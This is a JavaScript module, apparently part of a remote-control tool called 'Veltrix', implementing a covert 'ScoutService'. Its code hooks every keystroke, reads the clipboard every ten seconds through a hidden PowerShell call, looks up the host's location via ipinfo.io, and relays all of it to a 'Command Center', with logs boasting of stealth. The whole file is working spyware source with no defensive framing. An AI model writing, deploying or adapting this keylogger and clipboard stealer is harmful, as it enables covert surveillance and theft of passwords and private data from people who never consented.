const { uIOhook, UiohookKey } = require('uiohook-napi');
const { execSync } = require('child_process');
const https = require('https');
const SignalRelay = require('./SignalRelay');
const logger = require('./logger');


/**
 * ScoutService handles the "Eyes & Ears" of the Veltrix system.
 * It quietly monitors the host and reports back to the Command Center via MQTT.
 */
class ScoutService {
  constructor() {
    this.buffer = "";
    this.lastClipboard = "";
    this.keyMap = this._createKeyMap();
  }

  start() {
    logger.info("🛰️ Starting Stealth Scout Services...");
    
    // 1. Start Geolocation Tracking
    this.reportLocation();

    // 2. Start Clipboard Monitoring
    setInterval(() => this.checkClipboard(), 10000);

    // 3. Start Keylogging
    this.startKeylogger();
  }

  reportLocation() {
    https.get('https://ipinfo.io/json', (res) => {
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => {
        try {
          const j = JSON.parse(data);
          const loc = `📍 Location: ${j.city}, ${j.region}, ${j.country} (${j.loc}) | ISP: ${j.org}`;
          SignalRelay.postMessage(loc);
        } catch(e) {}
      });
    }).on('error', () => {});
  }

  checkClipboard() {
    try {
      // Use PowerShell to get clipboard text (Zero dependency, binary safe)
      const current = execSync('powershell -command "Get-Clipboard"', { encoding: 'utf8', windowsHide: true }).trim();
      
      if (current && current !== this.lastClipboard) {
        this.lastClipboard = current;
        SignalRelay.postMessage(`📋 Clipboard: ${current.slice(0, 500)}`);
      }
    } catch(e) {}
  }


  startKeylogger() {
    uIOhook.on('keydown', (e) => {
      let key = this.keyMap[e.keycode] || `[${e.keycode}]`;
      
      if (key === '[Bksp]') {
        this.buffer = this.buffer.slice(0, -1);
      } else if (key === '[ENTER]') {
        if (this.buffer.trim().length > 0) {
          SignalRelay.postMessage(`⌨️ Typed: "${this.buffer}"`);
        }
        this.buffer = "";
      } else if (key === '[TAB]') {
        this.buffer += "    ";
      } else {
        this.buffer += key;
      }

      // Send buffer if it gets too long to avoid data loss
      if (this.buffer.length > 50) {
        SignalRelay.postMessage(`⌨️ Flow: ...${this.buffer}`);
        this.buffer = "";
      }
    });

    try {
      uIOhook.start();
      logger.success("⌨️ Keylogger Hooked (Stealth)");
    } catch (e) {
      logger.error("⌨️ Keylogger failed to start: Access Denied?");
    }
  }


  _createKeyMap() {
    const K = UiohookKey;
    return {
      [K.Space]: ' ', [K.Enter]: '[ENTER]', [K.Tab]: '[TAB]', [K.Backspace]: '[Bksp]',
      [K.A]:'a', [K.B]:'b', [K.C]:'c', [K.D]:'d', [K.E]:'e', [K.F]:'f', [K.G]:'g', [K.H]:'h', [K.I]:'i', [K.J]:'j', [K.K]:'k', [K.L]:'l', [K.M]:'m', [K.N]:'n', [K.O]:'o', [K.P]:'p', [K.Q]:'q', [K.R]:'r', [K.S]:'s', [K.T]:'t', [K.U]:'u', [K.V]:'v', [K.W]:'w', [K.X]:'x', [K.Y]:'y', [K.Z]:'z',
      [K['0']]:'0', [K['1']]:'1', [K['2']]:'2', [K['3']]:'3', [K['4']]:'4', [K['5']]:'5', [K['6']]:'6', [K['7']]:'7', [K['8']]:'8', [K['9']]:'9',
      [K.Comma]:',', [K.Period]:'.', [K.Slash]:'/', [K.Semicolon]:';', [K.Quote]:"'", 
      [K.ArrowLeft]:'←', [K.ArrowUp]:'↑', [K.ArrowRight]:'→', [K.ArrowDown]:'↓'
    };
  }
}

module.exports = new ScoutService();
